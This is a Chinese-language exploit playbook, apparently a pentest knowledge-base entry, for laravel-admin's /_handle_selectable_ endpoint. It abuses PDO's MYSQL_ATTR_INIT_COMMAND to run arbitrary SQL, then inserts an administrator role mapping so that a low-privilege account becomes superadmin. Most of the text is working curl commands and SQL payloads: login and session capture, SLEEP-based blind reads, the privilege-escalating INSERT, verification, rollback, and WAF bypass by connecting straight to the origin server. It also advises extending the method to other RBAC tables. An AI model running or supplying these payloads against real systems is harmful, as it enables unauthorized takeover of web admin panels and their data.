# laravel-admin /_handle_selectable_ PDO → 任意 SQL 写库 → RBAC 提权到超管

## 一句话

分发器 `GET /adminlink/_handle_selectable_?selectable=PDO&args[...]` 在**认证后**把构造参数原样传给 `new PDO(...)`。
`args[3][1002]` = `PDO::MYSQL_ATTR_INIT_COMMAND`，连接一建立就在 MySQL 端执行一条语句。
因此只要已知 DB 凭据，就能不碰 RCE、不改口令、不新建管理员，**直接往 `admin_role_users` 插一行角色映射**，
让手上这个低权限代理账号在下一个请求变成超级管理员，并且删掉该行即完全还原。

这条链与「重置口令 / 新建管理员账号 / 外带 password hash」是**不同的证据**：权限边界的变化完全由
`admin_role_users` 里那一行决定，前后对照可复现（见 §6）。

## 前置条件

1. 目标为 laravel-admin 后台（默认路径 `/admin` 或自定义如 `/adminlink`），存在 `/_handle_selectable_` 路由。
   该路由在 `Authenticate` 之后，**必须先有一个能登录后台的会话**（实测最低权限的代理管理员即可）。
2. 已知 MySQL 的 DSN + 账号口令，且账号对 laravel 库有写权限（通常来自 `.env` 泄露，见 kb 条目
   `laravel-admin-handle-selectable-simplexmlelement-xxe-oob-fil` 的 XXE 外带）。
   本链不靠 SQL 注入点，靠的是 **PDO 连接属性参数注入**。
3. PHP 的 pdo_mysql 扩展正常；MySQL 侧允许 `INIT_COMMAND` 执行（默认允许）。
4. 直达源站更稳：`--resolve <vhost>:443:<origin_ip>` + `--noproxy '*'`，避免 CDN/WAF 拦长 URL。
5. 记录目标账号在 `admin_users` 的主键（下面用 `<UID>` 占位）；role 用 `admin_roles.slug='administrator'`。

> 脱敏说明：本条目中的 `<DB> / <DBUSER> / <DBPASS> / <UID>` 一律替换为目标实际值，不要把真凭据写进任何笔记。

## 第 0 步：登录拿会话 + 记基线（证明「本来没有权限」）

```bash
# 取登录页 CSRF，再提交
curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -c ck.txt \
  'https://TARGET/adminlink/auth/login' -o login.html
TOKEN=$(grep -oP 'name="_token" value="\K[^"]+' login.html | head -1)

curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt -c ck.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode 'username=<PROXY_USER>' \
  --data-urlencode 'password=<PROXY_PASS>' \
  'https://TARGET/adminlink/auth/login' -o /dev/null -w '%{http_code} %{redirect_url}\n'
# 期望 302 → /adminlink

curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt \
  'https://TARGET/adminlink/auth/users' -o base_users.html -w '%{http_code} %{size_download}\n'
```

**判据（基线必须成立，否则后面的"提权"没有对照意义）**：
- `/auth/users` 返回 200，体积为小的「无权访问」页（实测 38690B），`grep -c 'data-key=' base_users.html` = 0；
- `/adminlink` 首页能证明身份为低权限（如「当前身份 代理管理员」）。

## 第 1 步：验真 PDO 与 INIT_COMMAND 执行（时序对照，必做）

```bash
SEL=3
# 阳性：应 ≈ SLEEP 秒
curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt -G \
  'https://TARGET/adminlink/_handle_selectable_' \
  --data-urlencode 'selectable=PDO' \
  --data-urlencode 'args[0]=mysql:host=127.0.0.1;port=3306;dbname=<DB>' \
  --data-urlencode 'args[1]=<DBUSER>' \
  --data-urlencode 'args[2]=<DBPASS>' \
  --data-urlencode 'args[3][2]=6' \
  --data-urlencode "args[3][1002]=SELECT SLEEP($SEL)" \
  -o /dev/null -w '%{http_code} %{time_total}\n'

# 阴性对照：条件为假，应 ≈ 正常响应时间
  --data-urlencode "args[3][1002]=SELECT IF(1=2,SLEEP($SEL),0)"
```

**判据**：`HTTP 500` 是**正常**的（分发器产物不是 View，渲染阶段必然报错），只看时间。
- 阳性 `time_total ≈ SLEEP + 1s`（实测 4.04s / 对 1.51s）；
- 阴性 `time_total < SLEEP*0.85`；
- 两者都要跑。若阳性阴性都 ~1.1s → 连接失败（口令/DSN 错），INIT_COMMAND 根本没执行。
- `args[3][2]=6` 是样本沿用的连接超时属性，不是本链关键，可保留也可省。

## 第 2 步：盲读 `<UID>`（可选但推荐，避免插错人）

SELECT 的返回值会被丢弃、报错不回显，只能走时序：

```bash
# 假设 admin_users.id 为主键、username 唯一
--data-urlencode "args[3][1002]=SELECT IF((SELECT id FROM admin_users WHERE username='<PROXY_USER>')=<GUESS>,SLEEP(2),0)"
```

先二分猜范围再逐位确认；也可以直接用 `SELECT IF((SELECT COUNT(*) FROM admin_users WHERE username='<PROXY_USER>')=1,SLEEP(2),0)` 确认账号存在。
若不想盲读，可用第 3 步的 `SELECT id,<...>` 子查询形式，把「取 id」交给数据库自己做。

## 第 3 步：插入 RBAC 映射（核心写操作）

先确认表结构/命名（laravel-admin 1.5+ 为 `admin_roles(id,slug,name)` + `admin_role_users(role_id,user_id)`）：

```bash
--data-urlencode "args[3][1002]=SELECT IF((SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE() AND table_name='admin_role_users')=1,SLEEP(2),0)"
```

写入（幂等、带 SLEEP 作"确实执行到"的判据）：

```bash
PAYLOAD="INSERT INTO admin_role_users(role_id,user_id) \
SELECT id,<UID> FROM admin_roles WHERE slug='administrator' \
AND SLEEP(2)=0 \
AND NOT EXISTS(SELECT 1 FROM admin_role_users WHERE role_id=admin_roles.id AND user_id=<UID>)"
```

```bash
curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt -G \
  'https://TARGET/adminlink/_handle_selectable_' \
  --data-urlencode 'selectable=PDO' \
  --data-urlencode 'args[0]=mysql:host=127.0.0.1;port=3306;dbname=<DB>' \
  --data-urlencode 'args[1]=<DBUSER>' \
  --data-urlencode 'args[2]=<DBPASS>' \
  --data-urlencode 'args[3][2]=6' \
  --data-urlencode "args[3][1002]=$PAYLOAD" \
  -o /dev/null -w '%{http_code} %{time_total}\n'
```

**判据**：`HTTP 500` + `time_total > 2+1s`（实测 7.39s，含 SLEEP(2) 与 INSERT 开销）。
SLEEP 生效说明 `slug='administrator'` 命中、`AND SLEEP(2)=0` 恒真、INSERT 分支确实执行。
若只看到 1.1s 左右快速 500 → 语句没跑到（凭据/表名/语法问题），不要据此判定提权成功。

**常见坑**：
- MySQL 报 1093（不能从目标表做子查询）→ 用派生表包一层：
  `INSERT INTO admin_role_users(role_id,user_id) SELECT id,<UID> FROM (SELECT id FROM admin_roles WHERE slug='administrator') t`
  或分两步：先用 SLEEP 盲读拿到 role_id，再 `INSERT INTO admin_role_users(role_id,user_id) VALUES(<RID>,<UID>)`。
- 表有唯一键 → 用 `INSERT IGNORE` 或保留 `NOT EXISTS`；
- 老版本 laravel-admin 表名/列名可能不同（`role_users` / `role_id`+`user_id`），先按第 2 步查 information_schema 确认。

## 第 4 步：以同一会话验证权限边界已提升

**不要重新登录**（要证明提升发生在同一会话上）：

```bash
for p in auth/users auth/roles auth/permissions auth/logs config; do
  curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt \
    "https://TARGET/adminlink/$p" -o "post_${p//\//_}.html" -w "$p %{http_code} %{size_download}\n"
done
grep -c 'data-key=' post_auth_users.html
grep -c '无权访问' post_auth_users.html
```

**判据（实测值供对照）**：
- `/auth/users`：200，体积从 38690B → **137501B**，`<title>Admin | 管理员`，`<tr data-key>` 计 20 条，「无权访问」= 0；
- `/auth/roles`：200 69016B，表内含 `administrator`（2 行）；
- `/auth/permissions`：200 140694B，18 行；
- `/auth/logs`：200 173526B，20 行；
- `/config`：200 52356B（不再是 38615B 的拒绝页）。
- 负面对照：同会话改回普通权限后这些页面必须重新变小且出现「无权访问」。

若页面仍是拒绝页：laravel-admin 在部分版本会把角色/权限缓存在 session 或 `admin_menu` 缓存里，
先试 `GET /adminlink/auth/logout` 再登录（这会丢掉"同一会话"证据，只在必要时用），或清 `admin_permissions` 相关缓存。

## 第 5 步：回滚（必须做，且要有验证）

```bash
--data-urlencode "args[3][1002]=DELETE FROM admin_role_users WHERE user_id=<UID> AND role_id=(SELECT id FROM admin_roles WHERE slug='administrator')"
```

行存在性时序探针（有行 → SLEEP 生效；无行 → 快速返回）：

```bash
--data-urlencode "args[3][1002]=SELECT SLEEP(3) FROM admin_role_users WHERE user_id=<UID> LIMIT 1"
```

**判据**：探针 `time_total ≈ 1.1s`（实测 1.13s）表示无行；随后三个页面回到
38690/38690/38615B 的「无权访问」。这一步同时是**最强证据**：权限完全由该映射行决定，
不是"登录态被污染"或"缓存没清"。

## 失败原因排查（按命中率排序）

| 现象 | 原因 | 处理 |
|---|---|---|
| 500 且 `time ≈1.1s`，SLEEP 不生效 | DSN/账号口令错，或 127.0.0.1:3306 从 PHP 侧不可达 | 用 `.env` 原值逐字复制；先跑 `SELECT 1` 无法观测，改用正确口令的 SLEEP 对照 |
| 302 → 登录页 | 会话失效 / Cookie 未带上 | 重新登录；确认 `-b ck.txt` 与 Cookie 名 |
| 500 且 SLEEP 生效但页面没变 | `<UID>` 不是当前会话的 admin_users 主键 | 用第 2 步盲读 username→id；注意 `admin_users` 可能有多条同名 |
| 500 报 1093 | INSERT 的 SELECT 里子查询引用了目标表 | 派生表包裹或分两步 |
| 500 报 1146 | 表名不对（老版本 laravel-admin） | 查 information_schema 找 `*role*user*` 表 |
| INSERT 成功但页面仍拒绝 | 角色缓存 / 用了错误 role_id | 校验 `admin_roles.slug='administrator'` 对应 id；必要时清缓存 |
| 403/WAF 拦 URL | 长 payload 被规则命中 | `--resolve` 直连源站 + `--noproxy '*'`，参数全部 urlencode |

## 与其它原语的区别（别混淆结论）

- `selectable=SimpleXMLElement` → XXE 读 `.env`（拿凭据，只读）；
- `selectable=GuzzleHttp\Cookie\FileCookieJar` → `__destruct` 写盘；
- `selectable=PDO` + `args[3][1002]` → **本文**：可读（SLEEP 盲读）也可**写**（INSERT/DELETE/UPDATE），
  写侧才产生 RBAC 提权。只做只读盲注不写库，等于没拿到这条链。
- 提权后不要顺手改 `admin_users.password` 或新建管理员：那会破坏"边界提升由映射行决定"的证据，
  且留下不可回滚的脏状态。

## 适用面

任何 laravel-admin（z-song/laravel-admin）后台，只要：
① `/_handle_selectable_` 未做白名单；
② 攻击者有一个低权限后台账号；
③ 能拿到可连库凭据（`.env`、源码、配置泄露、同库其它注入点）。
同一手法可平移到其它 RBAC 表（如自研后台的 `role_user` / `user_roles`），
把 INSERT 目标换成对应映射表即可。